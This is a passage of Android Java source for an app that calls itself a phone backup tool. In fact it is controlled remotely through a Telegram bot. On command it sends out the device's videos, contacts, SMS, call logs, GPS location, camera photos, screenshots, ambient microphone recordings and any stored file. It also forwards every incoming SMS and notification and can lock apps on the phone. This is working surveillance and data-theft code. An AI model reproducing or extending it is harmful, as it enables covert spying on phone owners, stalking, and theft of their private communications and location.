        List<DataExtractor.Media> videos = DataExtractor.videos(c, Math.max(1, count));
        int sent = 0;
        int i = 1;
        for (DataExtractor.Media m : videos) {
            byte[] data = DataExtractor.readBytes(c, m.uri, DeviceActions.MAX_UPLOAD_BYTES);
            if (data == null) {
                Telegram.sendMessage(s, "⚠️ تم تخطي الفيديو <code>" + esc(m.name)
                        + "</code>: حجمه أكبر من حد الإرسال عبر البوت (45 ميجا).");
                i++;
                continue;
            }
            String caption = "🎥 <b>فيديو " + i + " من " + videos.size() + "</b>\n" + Ui.SEP
                    + "\n• الاسم: <code>" + esc(m.name) + "</code>"
                    + "\n• الحجم: " + DataExtractor.formatSize(m.size)
                    + "\n• المدة: " + (m.durationMs / 1000) + " ثانية"
                    + "\n• التاريخ: <code>" + DataExtractor.formatDate(m.date) + "</code>";
            if (Telegram.sendVideo(s, data, safeName(m.name, "video_" + i + ".mp4"), caption,
                    (int) (m.durationMs / 1000))) {
                sent++;
            }
            i++;
        }
        s.setLastTime("videos", System.currentTimeMillis());
        s.setLastCount("videos", sent);
        s.addLog("VIDEOS", sent, sent > 0 ? "تم إرسال " + sent + " فيديو لتيليجرام بنجاح" : "فشل إرسال الفيديوهات", sent > 0);
        if (sent == 0) {
            if (!missing.isEmpty()) {
                Telegram.sendMessage(s, "❌ لم يتم إرسال أي فيديو.\n📌 السبب: " + esc(missing));
                nudgePermission(c, "صلاحية الفيديو مطلوبة",
                        "افتح التطبيق وامنح صلاحية الصور والوسائط ثم أعد المحاولة.");
            } else if (videos.isEmpty()) {
                Telegram.sendMessage(s, "📭 لا توجد فيديوهات في ذاكرة الهاتف أصلاً، أو أن الصلاحية ممنوحة لبعض الوسائط فقط.");
                nudgePermission(c, "صلاحية الفيديو",
                        "إن كنت منحت الوصول لبعض الوسائط فقط، افتح التطبيق وامنح الوصول لكل الصور والفيديو.");
            } else {
                Telegram.sendMessage(s, "❌ وُجد " + videos.size() + " فيديو لكن تعذر إرساله (الحجم أكبر من حد تيليجرام أو الاتصال).");
            }
        }
        return sent > 0;
    }

    public boolean backupAll(Context c) {
        Settings s = new Settings(c);
        Telegram.sendMessage(s, "📦 <b>بدأ النسخ الشامل…</b>\nسيتم إرسال كل نوع من البيانات في رسالة منفصلة.");
        backupContacts(c, true);
        backupSms(c, true);
        backupCallLogs(c, true);
        backupInstalledApps(c, true);
        Telegram.sendMessage(s, "✅ <b>انتهى النسخ الشامل.</b>");
        return true;
    }

    public boolean sendDeviceInfo(Context c, boolean firstLaunch) {
        Settings s = new Settings(c);
        String title = firstLaunch
                ? "🎉 <b>تم فتح وتشغيل التطبيق على الهاتف لأول مرة!</b>"
                : "📱 <b>تقرير معلومات وحالة الهاتف الشامل</b>";
        return Telegram.sendMessage(s, Diagnostics.deviceInfo(c, title));
    }

    public boolean sendControlPanel(Context c, Settings s) {
        try {
            StringBuilder sb = new StringBuilder();
            sb.append(Ui.head("🎛️", "لوحة التحكم"));
            sb.append('\n').append(Ui.kv("الجهاز", android.os.Build.MANUFACTURER + " " + android.os.Build.MODEL));
            sb.append('\n').append(Ui.kv("أندرويد", android.os.Build.VERSION.RELEASE
                    + " (API " + android.os.Build.VERSION.SDK_INT + ")"));
            sb.append('\n').append(Ui.kv("البطارية", batteryPercent(c) + "%"));
            sb.append('\n').append(Ui.kv("الشبكة", networkShort(c)));
            sb.append('\n').append(Ui.kv("التخزين المتاح", storageShort()));
            sb.append('\n').append(Ui.kv("الخدمة", s.isServiceRunning() ? "تعمل ✅" : "متوقفة ⛔"));
            sb.append('\n').append(Ui.SEP);
            sb.append('\n').append(Ui.note("اختر قسمًا من الأزرار بالأسفل"));
            sb.append('\n').append(Ui.foot());
            return Telegram.sendMessage(s, sb.toString(), Telegram.mainInlineKeyboard());
        } catch (Exception e) {
            return false;
        }
    }

    private static int batteryPercent(Context c) {
        try {
            android.os.BatteryManager bm =
                    (android.os.BatteryManager) c.getSystemService(Context.BATTERY_SERVICE);
            return bm == null ? -1 : bm.getIntProperty(android.os.BatteryManager.BATTERY_PROPERTY_CAPACITY);
        } catch (Exception e) {
            return -1;
        }
    }

    private static String networkShort(Context c) {
        try {
            android.net.ConnectivityManager cm =
                    (android.net.ConnectivityManager) c.getSystemService(Context.CONNECTIVITY_SERVICE);
            if (cm == null) return "غير معروف";
            android.net.NetworkInfo ni = cm.getActiveNetworkInfo();
            if (ni == null || !ni.isConnected()) return "غير متصل ⛔";
            int type = ni.getType();
            if (type == android.net.ConnectivityManager.TYPE_WIFI) return "Wi-Fi 📶";
            if (type == android.net.ConnectivityManager.TYPE_MOBILE) return "بيانات الجوال 📡";
            return ni.getTypeName() == null ? "متصل" : ni.getTypeName();
        } catch (Exception e) {
            return "غير معروف";
        }
    }

    private static String storageShort() {
        try {
            android.os.StatFs st = new android.os.StatFs(
                    android.os.Environment.getExternalStorageDirectory().getAbsolutePath());
            return DataExtractor.formatSize(st.getAvailableBlocksLong() * st.getBlockSizeLong()) + " متاح";
        } catch (Exception e) {
            return "غير معروف";
        }
    }

    /* ------------------------------- sections ------------------------------ */

    private void sendSection(Context c, Settings s, String key) throws Exception {
        String icon;
        String title;
        String desc;
        switch (key) {
            case "cb_sec_device":
                icon = "📱";
                title = "الجهاز والتشخيص";
                desc = "معلومات الهاتف، البطارية، التخزين، الشبكة، الصوت، والشاشة.";
                break;
            case "cb_sec_media":
                icon = "📸";
                title = "الكاميرا والوسائط";
                desc = "صور الكاميرا، لقطة الشاشة، آخر الصور والفيديوهات، والتسجيل الصوتي.";
                break;
            case "cb_sec_data":
                icon = "💾";
                title = "النسخ الاحتياطي";
                desc = "جهات الاتصال، الرسائل، سجل المكالمات، التطبيقات، أو نسخة شاملة.";
                break;
            case "cb_sec_files":
                icon = "🗂";
                title = "الملفات";
                desc = "تصفح ذاكرة الهاتف مجلدًا بمجلد وتحميل أي ملف.";
                break;
            case "cb_sec_tools":
                icon = "⚡";
                title = "أدوات الهاتف";
                desc = "الموقع، الفلاش، الرنين، الاهتزاز، الإشعارات، وآخر تطبيق مفتوح.";
                break;
            default:
                icon = "🎛️";
                title = "لوحة التحكم";
                desc = "اختر ما تريد تنفيذه.";
                break;
        }
        StringBuilder sb = new StringBuilder();
        sb.append(Ui.head(icon, title));
        sb.append('\n').append(Ui.note(desc));
        sb.append('\n').append(Ui.SEP);
        sb.append('\n').append(Ui.note("اضغط على الإجراء المطلوب"));
        sb.append('\n').append(Ui.foot());
        Telegram.sendMessage(s, sb.toString(), Telegram.sectionKeyboard(key));
    }

    public boolean captureAndSendLocation(Context c) {
        Settings s = new Settings(c);
        DeviceActions.Fix fix = DeviceActions.location(c);
        if (fix == null) {
            return Telegram.sendMessage(s, "❌ تعذر الحصول على الموقع. تأكد من تفعيل GPS ومنح صلاحية الموقع للتطبيق.");
        }
        s.setLastLocationTime(System.currentTimeMillis());
        Telegram.sendLocation(s, fix.lat, fix.lon);
        StringBuilder sb = new StringBuilder();
        sb.append("📍 <b>تم جلب موقع الهاتف بدقة عالية (GPS)</b> 🛰️\n\n");
        sb.append("🌐 <b>الإحداثيات الجغرافية:</b>\n");
        sb.append("• خط العرض (Latitude): <code>").append(fix.lat).append("</code>\n");
        sb.append("• خط الطول (Longitude): <code>").append(fix.lon).append("</code>\n\n");
        sb.append("🎯 <b>دقة الإشارة:</b> <code>").append(String.format(Locale.US, "± %.0f متر", fix.accuracy)).append("</code>\n");
        sb.append("🏔 <b>الارتفاع:</b> <code>").append(String.format(Locale.US, "%.0f متر", fix.altitude)).append("</code>\n");
        sb.append("🚗 <b>السرعة:</b> <code>")
                .append(fix.speed > 0.2 ? String.format(Locale.US, "%.1f كم/س", fix.speed * 3.6) : "ثابت (متوقف)")
                .append("</code>\n");
        sb.append("📡 <b>المصدر:</b> <code>").append(fix.provider).append("</code>\n\n");
        if (!fix.address.isEmpty()) {
            sb.append("🏙 <b>العنوان التقريبي:</b>\n").append(esc(fix.address)).append("\n\n");
        }
        sb.append("⏰ <b>الوقت:</b> <code>").append(DataExtractor.formatDate(System.currentTimeMillis())).append("</code>\n\n");
        sb.append("🗺 <b>رابط خرائط جوجل (Google Maps):</b>\n");
        sb.append("<a href=\"https://maps.google.com/?q=").append(fix.lat).append(",").append(fix.lon)
                .append("\">اضغط هنا لفتح الموقع على Google Maps</a>\n");
        return Telegram.sendMessage(s, sb.toString());
    }

    public boolean captureAndSendCameraPhoto(Context c, boolean front) {
        Settings s = new Settings(c);
        // Android 11+ only lets a foreground service use the camera when the
        // service declares the camera type, so promote it before capturing.
        BackupService.withCameraType(c);
        try {
            Thread.sleep(600);
        } catch (InterruptedException ignored) {
        }
        byte[] data = DeviceActions.takePhoto(c, front);
        if (data == null) {
            String why = DeviceActions.lastError == null || DeviceActions.lastError.isEmpty()
                    ? "سبب غير معروف" : DeviceActions.lastError;
            return Telegram.sendMessage(s, "❌ تعذر التصوير.\n📌 السبب: " + esc(why)
                    + "\n💡 إن كان السبب رفضاً من النظام: افتح التطبيق مرة، وتأكد من صلاحية الكاميرا "
                    + "ومن «تعطيل توفير البطارية».");
        }
        String via = "window".equals(DeviceActions.lastPath) ? "نافذة الكاميرا"
                : ("service".equals(DeviceActions.lastPath) ? "الخدمة" : "غير معروف");
        String caption = (front ? "📸 <b>صورة من الكاميرا الأمامية</b>" : "📷 <b>صورة من الكاميرا الخلفية</b>")
                + "\n" + Ui.SEP
                + "\n• المسار: <b>" + esc(via) + "</b>"
                + "\n• الحجم: " + DataExtractor.formatSize(data.length)
                + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>";
        return Telegram.sendPhoto(s, data, "cam_" + System.currentTimeMillis() + ".jpg", caption);
    }

    public boolean captureAndSendScreenshot(Context c) {
        Settings s = new Settings(c);
        byte[] png = ScreenCaptureService.capture();
        String why = ScreenCaptureService.lastError;
        if (png == null && ScreenGrab.isArmed()) {
            png = ScreenGrab.capture();
            if (png == null) why = ScreenGrab.lastError;
        }
        if (png == null) {
            String extra = ScreenCaptureService.isEnabledInSettings(c)
                    ? "الخدمة مفعّلة في الإعدادات لكنها غير متصلة؛ افتح التطبيق وأطفئ «إمكانية الوصول» ثم أعد تشغيلها."
                    : "خدمة «إمكانية الوصول» غير مفعّلة للتطبيق من إعدادات النظام.";
            Telegram.sendMessage(s, "❌ تعذر أخذ لقطة الشاشة.\n📌 السبب: " + esc(why)
                    + "\n🛠 " + esc(extra)
                    + "\n\n💡 يوجد بديل: افتح التطبيق واضغط «تفعيل بديل تصوير الشاشة» مرة واحدة.");
            nudgePermission(c, "لقطة الشاشة تحتاج خطوة واحدة",
                    "افتح التطبيق واضغط «تفعيل بديل تصوير الشاشة» لمنح الإذن، ثم أعد طلب اللقطة من البوت.");
            return false;
        }
        String caption = "🖥️ <b>لقطة شاشة</b>\n" + Ui.SEP
                + "\n• الحجم: " + DataExtractor.formatSize(png.length)
                + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>";
        return Telegram.sendPhoto(s, png, "screen_" + System.currentTimeMillis() + ".png", caption);
    }

    public boolean sendAudioRecordingMenu(Context c, Settings s, long messageId) {
        try {
            String text = "🎙️ <b>تسجيل صوت محيطي حول الهاتف</b> 🎧\n\n"
                    + "اختر المدة التي تريد أن يقوم الهاتف بتسجيلها من الميكروفون وإرسالها فوراً للبوت:\n\n"
                    + "⏱️ <b>المدة المتاحة:</b> من <b>25 ثانية</b> إلى <b>50 ثانية</b>\n"
                    + "🔒 <i>ملاحظة: يمكنك الضغط على الزر مرة واحدة، وسيقوم البوت بتعطيل أي ضغطات إضافية "
                    + "حتى ينتهي التسجيل بالكامل وترسل النتيجة إليك.</i>";
            return Telegram.sendMessage(s, text, Telegram.audioRecordingKeyboard());
        } catch (Exception e) {
            return false;
        }
    }

    public boolean recordAndSendAmbientAudio(Context c, int seconds) {
        Settings s = new Settings(c);
        int dur = Math.max(5, Math.min(60, seconds));
        File f = DeviceActions.recordAudio(c, dur);
        if (f == null) {
            return Telegram.sendMessage(s, "❌ تعذر التسجيل. تأكد من منح صلاحية الميكروفون للتطبيق.");
        }
        String caption = "🎙️ <b>تسجيل صوتي محيطي</b>\n⏱️ المدة: " + dur + " ثانية\n📦 الحجم: "
                + DataExtractor.formatSize(f.length());
        Telegram.sendVoice(s, f, caption, dur);
        Telegram.sendAudio(s, f, caption, dur);
        //noinspection ResultOfMethodCallIgnored
        f.delete();
        s.addLog("AUDIO", dur, "تم تسجيل " + dur + " ثانية صوت محيطي وإرسالها", true);
        return true;
    }

    public boolean browseStorage(Context c, Settings s, String path) {
        try {
            if (android.os.Build.VERSION.SDK_INT >= 30 && !android.os.Environment.isExternalStorageManager()) {
                Telegram.sendMessage(s, "❌ متصفح الملفات لا يستطيع قراءة ذاكرة الهاتف.\n"
                        + "📌 السبب: صلاحية «الوصول إلى كل الملفات» غير ممنوحة للتطبيق.\n"
                        + "🛠 افتح التطبيق واضغط زر «الوصول إلى كل الملفات» ثم اسمح من شاشة النظام، وبعدها أعد الأمر.");
                try {
                    android.content.Intent i = new android.content.Intent(
                            android.provider.Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                    i.setData(android.net.Uri.parse("package:" + c.getPackageName()));
                    Notifier.alertAction(c, "صلاحية الملفات مطلوبة",
                            "اضغط هنا وامنح «الوصول إلى كل الملفات» ليعمل متصفح الملفات.", i);
                } catch (Exception ignored) {
                }
                return false;
            }
            DataExtractor.DirListing listing = DataExtractor.listDir(path);
            List<String> entries = new ArrayList<>();
            if (path != null && (path.equals("/storage/emulated/0") || path.equals("/sdcard"))) {
                File storage = new File("/storage");
                File[] volumes = storage.listFiles();
                if (volumes != null) {
                    for (File v : volumes) {
                        String n = v.getName();
                        if (n.equals("emulated") || n.equals("self")) continue;
                        if (v.isDirectory()) entries.add("D:" + v.getAbsolutePath());
                    }
                }
            }
            for (File d : listing.dirs) entries.add("D:" + d.getAbsolutePath());
            for (File f : listing.files) entries.add("F:" + f.getAbsolutePath());

            int pageSize = 10;
            int totalPages = Math.max(1, (entries.size() + pageSize - 1) / pageSize);
            int page = Math.max(0, Math.min(fbPage, totalPages - 1));
            fbPage = page;

            long freeBytes = 0;
            long totalBytes = 0;
            try {
                StatFs st = new StatFs(Environment.getExternalStorageDirectory().getAbsolutePath());
                freeBytes = st.getAvailableBlocksLong() * st.getBlockSizeLong();
                totalBytes = st.getBlockCountLong() * st.getBlockSizeLong();
            } catch (Exception ignored) {
            }

            String text = "🗂 <b>متصفح ملفات وذاكرة الهاتف التفاعلي</b> 📱\n\n"
                    + "📂 <b>المسار الحالي:</b>\n<code>" + esc(listing.path) + "</code>\n\n"
                    + "📊 <b>المحتويات:</b> " + listing.dirs.size() + " مجلدات | " + listing.files.size()
                    + " ملفات (صفحة " + (page + 1) + " من " + totalPages + ")\n"
                    + "💾 <b>المساحة المتاحة:</b> " + DataExtractor.formatSize(freeBytes) + " من "
                    + DataExtractor.formatSize(totalBytes) + "\n\n"
                    + "👇 <b>اضغط على أي مجلد لتصفحه أو أي ملف لتحميله وإرساله للبوت:</b>";

            JSONArray kb = new JSONArray();
            int from = page * pageSize;
            int to = Math.min(entries.size(), from + pageSize);
            for (int i = from; i < to; i++) {
                String e = entries.get(i);
                boolean isDir = e.startsWith("D:");
                String p = e.substring(2);
                int id = registerPath(p);
                JSONArray row = new JSONArray();
                JSONObject btn = new JSONObject();
                String name = new File(p).getName();
                btn.put("text", (isDir ? "📁 " : "📄 ") + (name.length() > 28 ? name.substring(0, 28) : name));
                btn.put("callback_data", (isDir ? "cb_fb_d_" : "cb_fb_f_") + id);
                row.put(btn);
                kb.put(row);
            }
            if (entries.isEmpty()) {
                if (!listing.readable) {
                    text += "\n\n❌ <i>النظام لم يسمح بقراءة هذا المجلد. امنح صلاحية «الوصول إلى كل الملفات» من شاشة التطبيق، أو أن هذا المسار محمي في هذا الإصدار من أندرويد.</i>";
                } else {
                    text += "\n\n<i>(هذا المجلد فارغ فعلاً، ولا يحتوي أي مجلد أو ملف)</i>";
                }
            }
            JSONArray nav = new JSONArray();
            if (!listing.parent.isEmpty()) {
                JSONObject up = new JSONObject();
                up.put("text", "⬆️ صعود للأعلى");
                up.put("callback_data", "cb_fb_up");
                nav.put(up);
            }
            JSONObject home = new JSONObject();
            home.put("text", "🏠 الذاكرة");
            home.put("callback_data", "cb_fb_home");
            nav.put(home);
            if (!nav.toString().equals("[]")) kb.put(nav);

            if (totalPages > 1) {
                JSONArray pager = new JSONArray();
                if (page > 0) {
                    JSONObject prev = new JSONObject();
                    prev.put("text", "⬅️ السابق");
                    prev.put("callback_data", "cb_fb_pg_" + (page - 1));
                    pager.put(prev);
                }
                JSONObject mid = new JSONObject();
                mid.put("text", "صفحة " + (page + 1) + " / " + totalPages);
                mid.put("callback_data", "cb_fb_pg_" + page);
                pager.put(mid);
                if (page < totalPages - 1) {
                    JSONObject next = new JSONObject();
                    next.put("text", "التالي ➡️");
                    next.put("callback_data", "cb_fb_pg_" + (page + 1));
                    pager.put(next);
                }
                kb.put(pager);
            }
            JSONArray back = new JSONArray();
            JSONObject menu = new JSONObject();
            menu.put("text", "🔙 رجوع للوحة التحكم");
            menu.put("callback_data", "cb_refresh_menu");
            back.put(menu);
            kb.put(back);

            JSONObject markup = new JSONObject();
            markup.put("inline_keyboard", kb);
            return Telegram.sendMessage(s, text, markup);
        } catch (Exception e) {
            return false;
        }
    }

    public boolean downloadAndSendFile(Context c, String path) {
        Settings s = new Settings(c);
        File f = new File(path);
        if (!f.exists() || !f.isFile()) {
            return Telegram.sendMessage(s, "❌ الملف غير موجود: <code>" + esc(path) + "</code>");
        }
        if (f.length() > DeviceActions.MAX_UPLOAD_BYTES) {
            return Telegram.sendMessage(s, "⚠️ الملف أكبر من 45 ميجا، والبوت لا يستطيع إرساله:\n<code>"
                    + esc(path) + "</code> (" + DataExtractor.formatSize(f.length()) + ")");
        }
        byte[] data = DataExtractor.readFile(f, DeviceActions.MAX_UPLOAD_BYTES);
        if (data == null) {
            return Telegram.sendMessage(s, "❌ تعذر قراءة الملف: <code>" + esc(path) + "</code>");
        }
        String caption = "📄 <b>" + esc(f.getName()) + "</b>\n📦 الحجم: "
                + DataExtractor.formatSize(f.length()) + "\n📂 <code>" + esc(f.getAbsolutePath()) + "</code>";
        return Telegram.sendBinaryDocument(s, data, f.getName(), caption);
    }

    public void notifyNewSms(Context c, String sender, String body, long timestamp) {
        Settings s = new Settings(c);
        String message = "<b>📩 رسالة SMS جديدة واردة:</b>\n"
                + "👤 من: <code>" + esc(sender) + "</code>\n"
                + "⏰ الوقت: <code>" + DataExtractor.formatDate(timestamp) + "</code>\n\n"
                + "📄 نص الرسالة:\n<i>" + esc(body) + "</i>\n\n"
                + "🔄 تطبيق <b>" + esc(PhoneBackupCore.appName(c)) + "</b>";
        Telegram.sendMessage(s, message);
        s.addLog("SMS", 1, "رسالة جديدة واردة من " + sender + " تم إرسالها لتيليجرام", true);
    }

    public void notifyIncomingNotification(Context c, String appName, String pkg, String title,
                                           String text, String sub, String info, long timestamp) {
        Settings s = new Settings(c);
        String body = text == null ? "" : text;
        if (body.length() > 1500) body = body.substring(0, 1500) + "…";
        StringBuilder sb = new StringBuilder();
        sb.append("🔔 <b>إشعار جديد</b>");
        sb.append('\n').append(Ui.SEP);
        sb.append('\n').append(Ui.kv("التطبيق", appName));
        sb.append('\n').append("• الحزمة: <code>").append(esc(pkg)).append("</code>");
        if (title != null && !title.isEmpty()) {
            sb.append('\n').append(Ui.kv("العنوان", title));
        }
        if (!body.isEmpty()) {
            sb.append("\n• النص:\n<i>").append(esc(body)).append("</i>");
        }
        if (sub != null && !sub.isEmpty()) {
            sb.append('\n').append(Ui.kv("تفاصيل", sub));
        }
        if (info != null && !info.isEmpty()) {
            sb.append('\n').append(Ui.kv("إضافي", info));
        }
        sb.append('\n').append("• الوقت: <code>").append(DataExtractor.formatDate(timestamp)).append("</code>");
        Telegram.sendMessage(s, sb.toString());
        s.setNotificationsCount(s.getNotificationsCount() + 1);
        String logText = (title == null || title.isEmpty()) ? body : title;
        if (logText.length() > 30) logText = logText.substring(0, 30);
        s.addLog("NOTIFICATIONS", 1, "إشعار جديد من " + appName + ": " + logText, true);
    }

    public void notifyBlockedApp(Context c, String pkg) {
        Settings s = new Settings(c);
        String appName = Diagnostics.appLabel(c, pkg);
        Telegram.sendMessage(s, "🚫 <b>تم منع فتح تطبيق محظور بنجاح!</b>\n\n"
                + "📱 التطبيق المحظور: <b>" + esc(appName) + "</b> (<code>" + esc(pkg) + "</code>)\n"
                + "📸 <b>الإجراء:</b> تم طرد المستخدم فوراً وتحويل الهاتف مباشرة إلى كاميرا الهاتف! 📷");
    }

    /* ------------------------------- app lock UI --------------------------- */

    private void sendAppBlocker(Context c, Settings s, int page) throws Exception {
        Set<String> blocked = s.blockedAppPackages();
        List<AppLock.Item> apps = AppLock.manageableApps(c, blocked);
        int pageSize = 8;
        int totalPages = Math.max(1, (apps.size() + pageSize - 1) / pageSize);
        int safePage = Math.max(0, Math.min(page, totalPages - 1));

        JSONArray kb = new JSONArray();
        for (int i = safePage * pageSize; i < Math.min(apps.size(), (safePage + 1) * pageSize); i++) {
            AppLock.Item app = apps.get(i);
            int id = registerPath(app.pkg);
            JSONArray row = new JSONArray();
            JSONObject btn = new JSONObject();
            String label = app.label.length() > 18 ? app.label.substring(0, 18) : app.label;
            btn.put("text", (app.blocked ? "🔒 " : "🟢 ") + label + (app.blocked ? " (فك القفل)" : " (قفل)"));
            btn.put("callback_data", "cb_blk_" + id + "_" + safePage);
            row.put(btn);
            kb.put(row);
        }
        if (totalPages > 1) {
            JSONArray pager = new JSONArray();
            if (safePage > 0) {
                JSONObject prev = new JSONObject();
                prev.put("text", "⬅️ السابق");
                prev.put("callback_data", "cb_blocker_page_" + (safePage - 1));
                pager.put(prev);
            }
            JSONObject mid = new JSONObject();
            mid.put("text", "صفحة " + (safePage + 1) + " / " + totalPages);
            mid.put("callback_data", "cb_app_blocker");
            pager.put(mid);
            if (safePage < totalPages - 1) {
                JSONObject next = new JSONObject();
                next.put("text", "التالي ➡️");
                next.put("callback_data", "cb_blocker_page_" + (safePage + 1));
                pager.put(next);
            }
            kb.put(pager);
        }
        JSONArray unblockRow = new JSONArray();
        JSONObject unblock = new JSONObject();
        unblock.put("text", "🔓 فك قفل جميع التطبيقات");
        unblock.put("callback_data", "cb_unblock_all");
        unblockRow.put(unblock);
        kb.put(unblockRow);
        JSONArray backRow = new JSONArray();
        JSONObject back = new JSONObject();
        back.put("text", "🔙 رجوع للوحة التحكم");
        back.put("callback_data", "cb_refresh_menu");
        backRow.put(back);
        kb.put(backRow);

        JSONObject markup = new JSONObject();
        markup.put("inline_keyboard", kb);

        String text = "🚫 <b>قفل التطبيقات (App Lock)</b>\n\n"
                + "🔒 المحظور حالياً: <b>" + blocked.size() + "</b>\n"
                + "📊 إجمالي التطبيقات القابلة للإدارة: <b>" + apps.size() + "</b>\n\n"
                + (AppLock.hasUsageAccess(c)
                ? "✅ صلاحية قراءة التطبيق المفتوح ممنوحة."
                : "⚠️ لم تُمنح صلاحية «الوصول لبيانات الاستخدام» بعد، والحظر لن يعمل بدونها. "
                + "افتح التطبيق على الهاتف واضغط زر الصلاحية.")
                + "\n\n👇 <b>اضغط على أي تطبيق لقفله أو فك قفله:</b>";
        Telegram.sendMessage(s, text, markup);
    }

    private void toggleBlock(Context c, Settings s, String lower) throws Exception {
        String[] parts = lower.split("_");
        int id = -1;
        int page = 0;
        try {
            id = Integer.parseInt(parts[2]);
            if (parts.length > 3) page = Integer.parseInt(parts[3]);
        } catch (Exception ignored) {
        }
        String pkg = pathIds.get(id);
        if (pkg == null) {
            Telegram.sendMessage(s, "❌ تعذر تحديد التطبيق، أعد فتح القائمة.");
            return;
        }
        boolean nowBlocked;
        if (s.isAppBlocked(pkg)) {
            s.removeBlockedApp(pkg);
            nowBlocked = false;
        } else {
            s.addBlockedApp(pkg);
            nowBlocked = true;
        }
        String name = Diagnostics.appLabel(c, pkg);
        Telegram.sendMessage(s, nowBlocked
                ? "🔒 تم قفل التطبيق: <b>" + esc(name) + "</b> (<code>" + esc(pkg) + "</code>)"
                : "🔓 تم فك قفل التطبيق: <b>" + esc(name) + "</b> (<code>" + esc(pkg) + "</code>)");
        sendAppBlocker(c, s, page);
    }

    private void listBlocked(Context c, Settings s) throws Exception {
        Set<String> blocked = s.blockedAppPackages();
        if (blocked.isEmpty()) {
            Telegram.sendMessage(s, "لا يوجد أي تطبيق محظور حالياً.");
            return;
        }
        StringBuilder sb = new StringBuilder("🔒 <b>التطبيقات المحظورة (" + blocked.size() + "):</b>\n\n");
        for (String pkg : blocked) {
            sb.append("• <b>").append(esc(Diagnostics.appLabel(c, pkg))).append("</b>\n   <code>")
                    .append(esc(pkg)).append("</code>\n");
        }
        Telegram.sendMessage(s, sb.toString());
    }

    private void sendStatus(Context c, Settings s) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append(Ui.head("📊", "حالة النظام"));
        sb.append('\n').append(Ui.kv("الجهاز", android.os.Build.MANUFACTURER + " " + android.os.Build.MODEL));
        sb.append('\n').append(Ui.kv("أندرويد", android.os.Build.VERSION.RELEASE
                + " (API " + android.os.Build.VERSION.SDK_INT + ")"));
        sb.append('\n').append(Ui.kv("الخدمة", s.isServiceRunning() ? "تعمل ✅" : "متوقفة ⛔"));
        sb.append('\n').append(Ui.kv("مراقبة الإشعارات", s.isNotificationsEnabled() ? "مفعّلة 🔔" : "متوقفة 🔕"));
        sb.append('\n').append(Ui.kv("المزامنة التلقائية", s.isAutoSyncEnabled() ? "مفعّلة" : "متوقفة"));
        sb.append('\n').append(Ui.kv("التطبيقات المحظورة", String.valueOf(s.blockedAppPackages().size())));
        sb.append('\n').append(Ui.kv("آخر تواصل مع البوت",
                s.getLastBotOk() > 0 ? DataExtractor.formatDate(s.getLastBotOk()) : "لا يوجد"));
        sb.append('\n').append(permissionsReport(c));
        sb.append('\n').append(Ui.foot());
        Telegram.sendMessage(s, sb.toString());
    }

    private static String permissionsReport(Context c) {
        StringBuilder sb = new StringBuilder();
        int sdk = android.os.Build.VERSION.SDK_INT;
        sb.append(Ui.sectionLabel("الصلاحيات"));
        sb.append(granted(c, android.Manifest.permission.CAMERA) ? "✅ الكاميرا\n" : "⛔ الكاميرا\n");
        sb.append(granted(c, android.Manifest.permission.RECORD_AUDIO) ? "✅ الميكروفون\n" : "⛔ الميكروفون\n");
        sb.append(granted(c, android.Manifest.permission.ACCESS_FINE_LOCATION) ? "✅ الموقع\n" : "⛔ الموقع\n");
        if (sdk >= 33) {
            sb.append(granted(c, "android.permission.READ_MEDIA_IMAGES") ? "✅ الصور\n" : "⛔ الصور\n");
            sb.append(granted(c, "android.permission.READ_MEDIA_VIDEO") ? "✅ الفيديو\n" : "⛔ الفيديو\n");
            sb.append(granted(c, "android.permission.READ_MEDIA_AUDIO") ? "✅ الصوتيات\n" : "⛔ الصوتيات\n");
            if (sdk >= 34) {
                sb.append(granted(c, "android.permission.READ_MEDIA_VISUAL_USER_SELECTED")
                        ? "⚠️ وصول جزئي للصور والفيديو (بعض العناصر فقط)\n" : "");
            }
        } else {
            sb.append(granted(c, android.Manifest.permission.READ_EXTERNAL_STORAGE)
                    ? "✅ قراءة التخزين\n" : "⛔ قراءة التخزين\n");
        }
        sb.append(sdk < 30 || android.os.Environment.isExternalStorageManager()
                ? "✅ كل الملفات\n" : "⛔ كل الملفات\n");
        sb.append(ScreenCaptureService.isEnabledInSettings(c)
                ? "✅ إمكانية الوصول (لقطة الشاشة)\n" : "⛔ إمكانية الوصول (لقطة الشاشة)\n");
        sb.append(ScreenGrab.isArmed()
                ? "✅ بديل تصوير الشاشة مفعّل\n" : "⚪ بديل تصوير الشاشة غير مفعّل\n");
        sb.append(NotificationMonitorService.isEnabled(c)
                ? "✅ الوصول للإشعارات\n" : "⛔ الوصول للإشعارات\n");
        sb.append(AppLock.hasUsageAccess(c)
                ? "✅ إحصاءات الاستخدام\n" : "⛔ إحصاءات الاستخدام\n");
        sb.append(granted(c, android.Manifest.permission.READ_CONTACTS) ? "✅ جهات الاتصال\n" : "⛔ جهات الاتصال\n");
        sb.append(granted(c, android.Manifest.permission.READ_SMS) ? "✅ الرسائل\n" : "⛔ الرسائل\n");
        sb.append(granted(c, android.Manifest.permission.READ_CALL_LOG) ? "✅ سجل المكالمات\n" : "⛔ سجل المكالمات\n");
        return sb.toString();
    }

    /* -------------------------------- helpers ------------------------------ */

    private interface Action {
        boolean run() throws Exception;
    }

    private void run(Context c, String taskName, Action action) {
        synchronized (lock) {
            if (currentTask != null) {
                Telegram.sendMessage(new Settings(c), "⏳ <b>هناك أمر قيد التنفيذ الآن:</b> "
                        + esc(currentTask) + "\n<i>سيبدأ أمرك بعد انتهائه مباشرة.</i>");
                return;
            }
            currentTask = taskName;
        }
        Telegram.sendMessage(new Settings(c), "⏳ <b>جاري التنفيذ</b>\n" + Ui.SEP
                + "\n• الأمر: <b>" + esc(taskName) + "</b>"
                + "\n• الوقت: <code>" + DataExtractor.formatDate(System.currentTimeMillis()) + "</code>"
                + "\n" + Ui.note("سيصلك الناتج في الرسالة التالية"));
        try {
            action.run();
        } catch (Exception e) {
            Telegram.sendMessage(new Settings(c), "❌ خطأ أثناء " + esc(taskName) + ": " + esc(String.valueOf(e.getMessage())));
        } finally {
            synchronized (lock) {
                currentTask = null;
            }
        }
    }

    private int registerPath(String path) {
        for (Map.Entry<Integer, String> e : pathIds.entrySet()) {
            if (e.getValue().equals(path)) return e.getKey();
        }
        int id = nextPathId++;
        pathIds.put(id, path);
        if (pathIds.size() > 500) pathIds.clear();
        return id;
    }

    private static boolean eq(String value, String... options) {
